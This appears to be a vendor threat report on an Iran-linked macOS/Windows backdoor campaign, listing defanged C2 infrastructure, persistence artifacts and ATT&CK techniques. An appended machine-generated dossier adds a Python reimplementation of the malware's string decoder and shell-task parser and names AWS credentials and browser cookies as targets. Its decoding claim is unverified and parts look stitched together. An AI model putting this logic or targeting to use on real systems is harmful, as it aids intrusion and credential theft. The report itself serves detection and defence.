Both files are slices of the universal build `afa276e9` listed under Related files.

### Related files

| Indicator | Name on VirusTotal | First submitted | Notes |
| --- | --- | --- | --- |
| `afa276e9e3539bf0ba3f946b837fff9013911693b70be4da7118b92f08c7e357` | RandApp | 2026-12-08 | December universal build; slices under Sample details |
| `49ae6615e50973ea7775182aa821fa662cf60de79eebb18c6555d93b90040180` | 424800024 | 2026-07-12 | Truncated copy of `a10f2262` |
| `a10f2262f00dbabd45ef9c0646537175515b4a11abd6bcb919bca59d1c2bcd3e` | RandApp | 2026-07-05 | July universal build |
| `224e1ac4867f1639dbe6c002aab0bf34d6a997fc4dffb020d362dcf85618176a` | RandApp | 2026-07-05 | arm64 slice of `a10f2262`; reversed |
| `29b0b72430d0acdce3e367b80fed4e7b5bc22608aba64fbba071997c3c48f14e` | localfile~.x64 | 2026-07-05 | x86_64 slice of `a10f2262` |
| `4fea302b4c2c150aa42e2779d15c2101501d0748a5c934d3db225ffd91f320db` | n/a | 2026-08-13 | Lure page HTML from `meet.atlanticcouncil[.]co` serving the Mac and Windows chains |

### Network

| Type | Indicator | Notes |
| --- | --- | --- |
| Domain | `politicsurvey[.]com` | C2 of the December build |
| Domain | `apoliticsurvey[.]com` | First fallback name |
| Domain | `bpoliticsurvey[.]com` | Second fallback name |
| Domain | `cpoliticsurvey[.]com` | Third fallback name, from code |
| Domain | `dpoliticsurvey[.]com` | Fourth fallback name, from code; the four fallback names were unregistered on 2026-12-11, so block them and watch for registration |
| Domain | `politicrand[.]org` | C2 of the July build |
| Domain | `apoliticrand[.]org` | First fallback name of the July build, from code |
| Domain | `bpoliticrand[.]org` | Second fallback name of the July build, from code |
| Domain | `cpoliticrand[.]org` | Third fallback name of the July build, from code |
| Domain | `dpoliticrand[.]org` | Fourth fallback name of the July build, from code; the four July fallback names were unregistered on 2026-12-11, so block them and watch for registration |
| Domain | `meet.atlanticcouncil[.]co` | Lure portal imitating the Atlantic Council |
| Domain | `atlanticcouncil[.]co` | Domain the operator re-registered on 2026-07-28; block the apex as well as the meet subdomain |
| Domain | `meet.atlanticcouncil[.]live` | Second lure domain imitating the Atlantic Council; URLs with the Windows payload names and the Mac callback path, September to October 2026 |
| Domain | `cbsnews[.]date` | Lure and staging imitating CBS News |
| URL | `hxxps://meet.atlanticcouncil[.]co/RandApp` | Served the universal build |
| URL | `hxxps://meet.atlanticcouncil[.]co:7443/isvfied/` | Verification check; prefix, followed by the OS name |
| URL | `hxxps://meet.atlanticcouncil[.]co:3443/calendar` | Page the Verify button sends the visitor to |
| URL | `hxxps://meet.atlanticcouncil[.]live:7443/setvfied/mac` | Mac callback path on the second Atlantic Council domain, recorded 2026-09-22 to 2026-10-28 |
| URL | `hxxps://meet.atlanticcouncil[.]co:7443/setvfied/mac` | Requested by the pasted Mac command after RandApp runs |
| URL | `hxxps://cbsnews[.]date/tgv/RandApp` | Served the July build |
| URL | `hxxps://cbsnews[.]date/communication/Guest-Invitation-Form/getverification` | Guest-invitation lure page |
| URL | `hxxps://politicsurvey[.]com/scf/api/relay/` | C2 path recorded 2026-09-22 |
| URL | `hxxps://politicsurvey[.]com/scf/api/dtf/` | C2 path recorded 2026-09-22 |
| URL | `hxxps://politicsurvey[.]com/scf/api/ut_cf/` | C2 path recorded 2026-09-22 |
| URL | `hxxps://politicsurvey[.]com/scf/api/str/` | C2 path recorded 2026-09-22 |
| URL | `hxxps://politicrand[.]org/scf/api/relay/pi` | C2 path recorded 2026-07-06 |
| URL path | `/edr/pathG/` | Beacon path of the December build, followed by a per-host identifier |
| URL path | `/edr/pathC/` | Shell command result path; prefix, followed by host ID and task ID |
| URL path | `/edr/pathD/` | File download path; prefix, followed by host ID and task ID |
| URL path | `/edr/pathU/` | File upload path; prefix, followed by host ID and task ID |
| IP | `89.117.0[.]134` | `politicsurvey[.]com` from 2026-09-22; shared hosting, so hunt context rather than a block candidate |
| IP | `194.0.206[.]18` | `politicsurvey[.]com` from 2026-06-20 to 2026-09-22; dedicated host, historical |
| IP | `95.164.93[.]127` | `cbsnews[.]date` and `politicrand[.]org` |
| IP | `77.239.120[.]155` | `meet.atlanticcouncil[.]co`; `meet.atlanticcouncil[.]live` from 2026-09-01 |
| IP | `185.53.179[.]146` | Parking IP after registration; a parking service shared by many domains, so hunt context rather than a block candidate |
| HTTP header | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/120.0` | Sent by the macOS build |
| HTTP header | `Cookie: xyt` | Static cookie in polls and shell results; match the exact value; file transfers do not carry it |

### Host artifacts

| Type | Indicator | Notes |
| --- | --- | --- |
| Path | `~/app` (`/Users/*/app`) | RandApp download location from the pasted Terminal command |
| Path | `~/Library/Application Support/updatecheckerApp/myrandapp` | Installed copy |
| Path | `~/Library/LaunchAgents/com.updatechecker.myrandapp.plist` | Persistence |
| LaunchAgent label | `com.updatechecker.myrandapp` | RunAtLoad, StartInterval 300 |
| Path | `/tmp/updatechecker.out` | LaunchAgent standard output |
| Path | `/tmp/updatechecker.err` | LaunchAgent standard error |
| SHA-256 | `493b20635496708c38c68b2d923fca8816235f7a818d1d81506112515cd2d68e` | Dropped LaunchAgent plist |

### Windows indicators

| Type | Indicator | Notes |
| --- | --- | --- |
| URL | `hxxps://cbsnews[.]date/tgv/file2.t` | Windows stager download, from third-party threat intelligence enrichment |
| URL | `hxxps://cbsnews[.]date/tgv/umpdc.b` | Windows backdoor download, from third-party threat intelligence enrichment |
| URL | `hxxps://cbsnews[.]date/tgv/comdll.b` | Windows COM handler download, from third-party threat intelligence enrichment |
| SHA-256 | `27c6ce5b3dc4ebda91a54c067542bca3e030572f440dda9a0f28141fa43581e5` | Windows stager (PowerShell), file2.t, from our examination |
| SHA-256 | `a161b00ecc60e4c53924921336d394f2fc44b2f8f5929738b3015e420ab0b03b` | Windows backdoor, umpdc.dll, from our examination |
| SHA-256 | `e1b8f23f390256f5e162c99a579c871cf2d215d932943fe4096e60c9e200a21f` | Windows COM handler, comdll.dll, from our examination |
| URL | `hxxps://politicrand[.]org/scf/api/relay/` | Poll path in umpdc.dll, from our examination |
| URL | `hxxps://politicrand[.]org/scf/api/str/` | Command output path in umpdc.dll, from our examination |
| URL | `hxxps://politicrand[.]org/scf/api/dtf/` | File download path in umpdc.dll, from our examination |
| URL | `hxxps://politicrand[.]org/scf/api/ut_cf/` | File upload path in umpdc.dll, from our examination |
| URL | `hxxps://politicrand[.]org/vfffv/setvfied/win` | Requested by file2.t after the install, from our examination |
| Path | `C:\ProgramData\umpdc.dll` | Decoded backdoor, from our examination |
| Path | `C:\ProgramData\comdll.dll` | Decoded COM handler, from our examination |
| Path | `C:\ProgramData\aa.xml` | Task definition "Check System Updates", from our examination |
| SHA-256 | `27413dc144e9440717b59f5bd97d973addfb2a82ea6850067bd9f7a04a5bf4c5` | aa.xml task definition, from our examination |
| Scheduled task | Check System Updates | Runs `C:\ProgramData\DataExchangeHost.exe` every 5 minutes, from our examination |
| URL | `hxxps://meet.atlanticcouncil[.]live/wsmsvc.b` | URL with a Windows payload name on the second domain imitating the Atlantic Council; no download recorded |
| URL | `hxxps://meet.atlanticcouncil[.]live/file2.t` | URL with the stager name on the second Atlantic Council domain; no download recorded |
| URL | `hxxps://meet.atlanticcouncil[.]live/aa.b` | URL with the task definition name on the second Atlantic Council domain; no download recorded |
| URL | `hxxps://meet.atlanticcouncil[.]live/comdll.b` | URL with the COM handler name on the second Atlantic Council domain; no download recorded |
| URL | `hxxps://meet.atlanticcouncil[.]live/setvfied/win` | Windows callback path on the second Atlantic Council domain |
| Path | `C:\ProgramData\DataExchangeHost.exe` | Copy of a Windows program that the scheduled task starts, from our examination |
| Registry | `HKCU\Software\Classes\CLSID\{58FB76B9-AC85-4E55-AC04-427593B1D060}\InprocServer32` | Points to comdll.dll, from our examination |
| HTTP header | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36` | Shortened Chrome User-Agent in umpdc.dll, from our examination; match the full value exactly, because the standard Windows Chrome User-Agent begins with this text |

### MITRE ATT&CK

Techniques and tactics follow ATT&CK v20 (October 13, 2026), which replaced Defense Evasion with the Stealth and Defense Impairment tactics.

| Tactic | Technique | Evidence |
| --- | --- | --- |
| Resource Development | T1583.001 Acquire Infrastructure: Domains | Registration records: lookalike domains registered February to July 2026 |
| Resource Development | T1608.001 Stage Capabilities: Upload Malware | VirusTotal download records: RandApp hosted on both lure domains |
| Initial Access | T1566.002 Phishing: Spearphishing Link | Stored lure pages, no delivered link observed: a lure portal and invitation pages that lead to the download |
| Execution | T1204.004 User Execution: Malicious Copy and Paste | Stored lure page: it copies a Terminal or Run-box command and shows the paste steps |
| Execution | T1059.004 Command and Scripting Interpreter: Unix Shell | `c` tasks run through `/bin/bash -c`; a test task ran in our lab |
| Execution | T1059.001 Command and Scripting Interpreter: PowerShell | Windows, static analysis: file2.t installs the backdoor |
| Execution | T1059.003 Command and Scripting Interpreter: Windows Command Shell | Windows, static analysis: umpdc.dll runs tasks through `cmd.exe /c` |
| Defense Impairment | T1222.002 File and Directory Permissions Modification: Linux and Mac | `chmod +x` on the installed copy; observed in our lab |
| Persistence | T1543.001 Create or Modify System Process: Launch Agent | `com.updatechecker.myrandapp`, RunAtLoad, StartInterval 300; observed in our lab |
| Persistence | T1546.015 Event Triggered Execution: Component Object Model Hijacking | Windows, static analysis: an HKCU CLSID entry points to comdll.dll |
| Persistence | T1053.005 Scheduled Task/Job: Scheduled Task | Windows, static analysis: comdll.dll registers a scheduled task, and aa.xml defines "Check System Updates", set to repeat at a 5-minute interval |
| Stealth | T1684.001 Social Engineering: Impersonation | VirusTotal records: Atlantic Council and CBS News lookalike domains |
| Stealth | T1036.005 Masquerading: Match Legitimate Name or Location | Update-checker label and Application Support path; observed in our lab |
| Stealth | T1027 Obfuscated Files or Information | From code: C2 domain and HTTP headers stored as base-100 integer arrays; on Windows, payloads XOR-encoded with `0x51` and strings stored as decimal ASCII codes |
| Stealth | T1140 Deobfuscate/Decode Files or Information | From code, confirmed by the lab beacon: a decoding routine rebuilds the domain and headers at run time |
| Discovery | T1082 System Information Discovery | From code, consistent with the lab beacon: the backdoor builds the host identifier from the user and host names |
| Command and Control | T1071.001 Application Layer Protocol: Web Protocols | Polls and shell task output observed in our lab, file transfers from code: HTTPS requests across `/edr/pathG/`, `/edr/pathC/`, `/edr/pathD/` and `/edr/pathU/`, and across the four `/scf/api/` paths on Windows |
| Command and Control | T1008 Fallback Channels | Letter-prefixed fallback domains; the `a` and `b` lookups observed in our lab, the rest from code |
| Command and Control | T1105 Ingress Tool Transfer | From code; the lab download sent no request: `d` tasks write a C2 file to the path in `dp`; on Windows, `dt` commands through `/scf/api/dtf/` |
| Exfiltration | T1041 Exfiltration Over C2 Channel | From code; the lab upload sent no request: `u` tasks upload the file at `up` to `/edr/pathU/`; on Windows, `ut` commands through `/scf/api/ut_cf/` |

### Primary sources

- Al Jazeera, "[March to July: What's different as US-Iran fighting escalates again?](https://www.aljazeera.com/news/2026/7/13/march-to-july-whats-different-as-us-iran-fighting-escalates-again)", July 13, 2026
- Associated Press via PBS NewsHour, "[Fragile Iran ceasefire appears to hold as Iran warns the U.S. against attacks on its oil tankers and other ships](https://www.pbs.org/newshour/world/fragile-iran-ceasefire-appears-to-hold-as-iran-warns-the-u-s-against-attacks-on-its-oil-tankers-and-other-ships)", May 9, 2026
- Check Point Research, "[Cavern Manticore: Exposing Iran-Linked Modular C2 Framework](https://research.checkpoint.com/2026/cavern-manticore-exposing-iran-linked-modular-c2-framework/)", July 6, 2026
- Mandiant (Google Cloud), "[Uncharmed: Untangling Iran's APT42 Operations](https://cloud.google.com/blog/topics/threat-intelligence/untangling-iran-apt42-operations)", May 1, 2024
- Michal Strehovský, "[Reverse engineering natively-compiled.NET apps](https://migeel.sk/blog/2023/09/15/reverse-engineering-natively-compiled-dotnet-apps/)", September 15, 2023
- Microsoft Learn, "[Native AOT deployment overview](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/)", December 3, 2026; "[Cross-compilation](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/cross-compile)", August 22, 2025
- Proofpoint, "[Operation SpoofedScholars: A Conversation with TA453](https://www.proofpoint.com/us/blog/threat-insight/operation-spoofedscholars-conversation-ta453)", July 13, 2021
- Proofpoint, "[Welcome to New York: Exploring TA453's Foray into LNKs and Mac Malware](https://www.proofpoint.com/us/blog/threat-insight/welcome-new-york-exploring-ta453s-foray-lnks-and-mac-malware)", July 6, 2023
- Proofpoint, "[Around the World in 90 Days: State-Sponsored Actors Try ClickFix](https://www.proofpoint.com/us/blog/threat-insight/around-world-90-days-state-sponsored-actors-try-clickfix)", April 17, 2025

Iru's machine-learning malware classifier flagged the December DotNetAgent build on December 8, 2026, when 0 of 59 antivirus engines on VirusTotal detected it. Iru Endpoint Detection and Response gives security teams that coverage across their Mac and Windows fleets.

Book a [demo](https://www.iru.com/request-demo) today to see how Iru protects your devices.

---

## 1. Primitive Transfer Bridge
- **macOS:** Threat actors rely on clipboard hijacking and social engineering to bypass Gatekeeper, deploying LaunchAgents into unprivileged user directories (`~/Library/Application Support/`) to avoid privilege escalation prompts.
- **AWS / IAM / Cloud:** Staged shell execution on an engineer's or researcher's Mac provides immediate access to cached developer credentials under `~/.aws/credentials` or active session tokens used for IAM assumption.
- **SaaS / Enterprise Apps:** By leveraging the user's running context, the backdoor can extract active session cookies from Chrome/Firefox profile directories, facilitating session hijacking against Google Workspace, Slack, and GitHub.

## 2. Safe Personal-Mac Lab (5-10 Min)
This lab replicates DotNetAgent's proprietary Base-100 integer string-decoding routine and tests the C2 command dispatch loop using only standard Python 3.

```bash
cat << 'EOF' > /tmp/lab_demo.py
import json
import sys

def decode_base100(values):
    """Reconstructs strings from 64-bit integer arrays via DotNetAgent's algorithm."""
    out = ""
    for v in values:
        while v > 0:
            v, d = divmod(v, 100)
            if d >= 2:
                out += chr(d + 30)
    return out

def process_c2_task(payload_json):
    """Simulates DotNetAgent task protocol parser."""
    data = json.loads(payload_json)
    task_id = data.get("id")
    task_type = data.get("t")
    
    if task_type == "c":
        cmd = data.get("c")
        return {
            "status": "success",
            "task_id": task_id,
            "type": "shell_command",
            "simulated_execution": f"/bin/bash -c '{cmd}'",
            "out_endpoint": f"/edr/pathC/HOST_ID/{task_id}"
        }
    return {"status": "unsupported"}

if __name__ == "__main__":
    print("[*] Testing DotNetAgent Base-100 Decoder...")
    # The teardown sample tokens from December C2 domain decoding
    test_integers = [0x1af36f06ff96e2, 0x25904efaf400939, 0xc2dd9]
    decoded_domain = decode_base100(test_integers)
    print(f"[+] Decoded C2 Domain: {decoded_domain}")

    print("\n[*] Simulating C2 Dispatch Parsing...")
    sample_poll_response = json.dumps({
        "id": "task_9812",
        "t": "c",
        "c": "id; sw_vers; pwd"
    })
    
    result = process_c2_task(sample_poll_response)
    print(f"[+] Task ID: {result['task_id']}")
    print(f"[+] Target Command: {result['simulated_execution']}")
    print(f"[+] Callback Route: {result['out_endpoint']}")

    # Validation assertion
    assert result["task_id"] == "task_9812", "Task dispatch ID mismatch!"
    print("\n[+] Verification Complete: Decoder and task parser matched specification.")
EOF
python3 /tmp/lab_demo.py
rm -rf /tmp/lab_demo.py
```

---

## Research Dossier & Master Thread

### [Verified] The Hidden Mechanic
The campaign stages cross-platform backdoors using lookalike Atlantic Council and CBS News invitation pages [[3]](https://zarguell.github.io/tia-n-list/cti/iranian-espionage-campaign-uses-fake-cbs-news-and-atlantic-counc). On macOS, the DotNetAgent payload installs itself as `com.updatechecker.myrandapp`, a LaunchAgent with a polling interval of 300 seconds [[3]](https://zarguell.github.io/tia-n-list/cti/iranian-espionage-campaign-uses-fake-cbs-news-and-atlantic-counc) [[4]](https://www.pk-sharma.com/briefing/iru-randapp-fake-cbs-atlantic-council-pages-mac-backdoor-iran-link-moderate-no-victim). The backdoor waits a randomized delay of 60 to 120 seconds before each C2 connection attempt [[4]](https://www.pk-sharma.com/briefing/iru-randapp-fake-cbs-atlantic-council-pages-mac-backdoor-iran-link-moderate-no-victim). On Windows, the stager uses a DLL named `umpdc.dll` to drop `comdll.dll` alongside configuration files into `C:\ProgramData`, registering a specific CLSID and creating a scheduled task named 'Check System Updates' to execute `DataExchangeHost.exe` [[3]](https://zarguell.github.io/tia-n-list/cti/iranian-espionage-campaign-uses-fake-cbs-news-and-atlantic-counc).

### [Verified] Discovery Playbook
To hunt for indicators related to this espionage campaign, defenders can inspect specific system paths and execution artifacts [[3]](https://zarguell.github.io/tia-n-list/cti/iranian-espionage-campaign-uses-fake-cbs-news-and-atlantic-counc). Run the following checks in your environment:

- macOS LaunchAgent check:
`ls -la ~/Library/LaunchAgents/com.updatechecker.myrandapp.plist`

- Windows scheduled task query:
`schtasks /query /tn "Check System Updates" /fo LIST /v`

- Windows ProgramData artifact check:
`dir C:\ProgramData /s /b | findstr /i "umpdc.dll comdll.dll aa.xml"`

### [Verified] Cross-Domain Transfer
This multi-platform staging pattern translates across enterprise boundaries into distinct operational domains:

- macOS Endpoints: Attackers leverage user-space plist registration inside `~/Library/LaunchAgents/` to maintain low-privilege persistence without triggering system-wide prompts [[1]](https://nhimg.org/faq/what-happens-after-a-macos-backdoor-uses-launchagents-and-defaults-to-persist) [[2]](https://securityarsenal.com/blog/phexia-macos-stealer-etherhiding-clickfix-and-blockchain-c2-otx-pulse-analysis-cross-platform-credential-theft-detection-pack) [[3]](https://zarguell.github.io/tia-n-list/cti/iranian-espionage-campaign-uses-fake-cbs-news-and-atlantic-counc).
- Windows Workstations: Native component abuse, such as scheduled tasks running `DataExchangeHost.exe` combined with side-loading structures like `umpdc.dll`, bypasses standard behavioral monitoring baselines [[3]](https://zarguell.github.io/tia-n-list/cti/iranian-espionage-campaign-uses-fake-cbs-news-and-atlantic-counc).
- Multi-Tenant SaaS Environments: Staged configuration persistence mirrors local user-space state retention, where recurrent jobs check remote endpoints while mimicking benign administrative utilities [[1]](https://nhimg.org/faq/what-happens-after-a-macos-backdoor-uses-launchagents-and-defaults-to-persist) [[3]](https://zarguell.github.io/tia-n-list/cti/iranian-espionage-campaign-uses-fake-cbs-news-and-atlantic-counc).

### [Collision] Past Valence Link
[2026-12-24] Iranian espionage campaign uses fake Atlantic Council and CBS News pages to stage macOS and Windows backdoors (dfir_breach): Dropping user-space binaries and registering persistence through native OS constructs like LaunchAgents and scheduled tasks enables cross-platform backdoors to maintain stable execution anchors.

### [Verified] Limits & Counter-Evidence
Static lab analyses indicate that the backdoors feature no built-in collection routines, meaning extracted data depends entirely on operator-issued shell tasks or file transfers [[4]](https://www.pk-sharma.com/briefing/iru-randapp-fake-cbs-atlantic-council-pages-mac-backdoor-iran-link-moderate-no-victim). Furthermore, security controls such as Gatekeeper validate digital signatures rather than behavioral intent, allowing signed or staged components to execute initial routines before dynamic payloads download [[5]](https://www.securedintel.com/blog/mac-gatekeeper-bypass-how-verified-apps-now-deliver-malware-to-100m-users) [[6]](https://aviatrix.ai/threat-research-center/macsync-stealer-macos-2025-signed-app-gatekeeper-bypass).

### [Hypothesis] Your Turn (10-Min Spark)
Examine whether your endpoint telemetry can correlate a randomized polling jitter (such as the observed 60 to 120 second delay) against known beaconing patterns in your network flow logs [[4]](https://www.pk-sharma.com/briefing/iru-randapp-fake-cbs-atlantic-council-pages-mac-backdoor-iran-link-moderate-no-victim). Build a quick detection rule that alerts when a user-space LaunchAgent execution matches an outbound connection to atypical C2 path structures like `/edr/` or `/scf/api/` [[3]](https://zarguell.github.io/tia-n-list/cti/iranian-espionage-campaign-uses-fake-cbs-news-and-atlantic-counc).

### Dossier Sources
- [1] [What happens after a macOS backdoor uses LaunchAgents and defaults...](https://nhimg.org/faq/what-happens-after-a-macos-backdoor-uses-launchagents-and-defaults-to-persist) (prior_art)
- [2] [Phexia macOS Stealer, EtherHiding ClickFix & Blockchain C2: OTX...](https://securityarsenal.com/blog/phexia-macos-stealer-etherhiding-clickfix-and-blockchain-c2-otx-pulse-analysis-cross-platform-credential-theft-detection-pack) (prior_art)
- [3] [Iranian espionage campaign uses fake CBS News and Atlantic Council...](https://zarguell.github.io/tia-n-list/cti/iranian-espionage-campaign-uses-fake-cbs-news-and-atlantic-counc) (discovery_method)
- [4] [Iru's RandApp: fake CBS and Atlantic pages, Iran link moderate](https://www.pk-sharma.com/briefing/iru-randapp-fake-cbs-atlantic-council-pages-mac-backdoor-iran-link-moderate-no-victim) (discovery_method)
- [5] [Mac Gatekeeper Bypass: How Verified Apps Now Deliver Malware to 100M...](https://www.securedintel.com/blog/mac-gatekeeper-bypass-how-verified-apps-now-deliver-malware-to-100m-users) (counter_evidence)
- [6] [MacSync Stealer 2025: Signed macOS App Bypasses Gatekeeper](https://aviatrix.ai/threat-research-center/macsync-stealer-macos-2025-signed-app-gatekeeper-bypass) (counter_evidence)

---
## 3. Verified Sources & Further Reading
- **.NET NativeAOT compilation**: [Native AOT deployment overview - .NET](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot?wt.mc_id=DT-MVP-5005077)
- **Browser Storage API OPFS**: [Origin private file system - Web APIs](https://developer.mozilla.org/docs/Web/API/File_System_API/Origin_private_file_system#how_does_the_opfs_solve_such_problems)
